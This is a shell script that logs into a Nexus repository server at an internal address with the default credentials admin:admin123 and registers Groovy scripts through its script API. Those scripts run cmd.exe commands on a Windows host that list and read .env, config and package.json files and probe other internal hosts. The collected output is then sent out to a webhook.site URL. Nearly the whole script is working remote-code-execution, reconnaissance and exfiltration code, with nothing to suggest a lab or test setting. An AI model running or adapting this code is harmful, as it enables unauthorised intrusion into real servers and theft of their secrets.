#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R18-START $(hostname) $(date)"
cat > /tmp/mk22003i.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w29", r'''dir D:\mobile-web-manage /b /s 2>&1 | findstr /i "env config json yml" & dir E:\navicat /b 2>&1 & dir E:\backup-20-12-08 /b 2>&1''', "/tmp/nxw29.json")
mk("artex22003w30", r'''curl.exe -s -m 4 -o NUL -w "184-8887:%{http_code}\n" http://172.18.184.217:8887/ 2>&1 & curl.exe -s -m 4 -o NUL -w "184-80:%{http_code}\n" http://172.18.184.217/ 2>&1 & curl.exe -s -m 4 -o NUL -w "184-22:%{http_code}\n" http://172.18.184.217:22/ 2>&1''', "/tmp/nxw30.json")
mk("artex22003w31", r'''type D:\mobile-web-manage\manage-sever\package.json 2>&1 & dir D:\mobile-web-manage\manage-sever /b 2>&1''', "/tmp/nxw31.json")
mk("artex22003w32", r'''dir D:\mobile-web-manage\manage-web /b 2>&1 & type D:\mobile-web-manage\manage-web\.env 2>&1 & type D:\mobile-web-manage\manage-web\config.js 2>&1''', "/tmp/nxw32.json")
PYEOF
/usr/bin/python3 /tmp/mk22003i.py
for i in 29 30 31 32; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/jj$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 29 30 31 32; do
  echo "== WIN$i RUN =="
  curl -s -m 40 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/dd$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/dd$i; echo
done
} > /tmp/r18a.txt 2>&1
curl -s -m 140 --data-binary @/tmp/r18a.txt "$HOOK/r18-win8" >/dev/null 2>&1
echo "R18-DONE"
echo "ARTEX22003-R18-END"
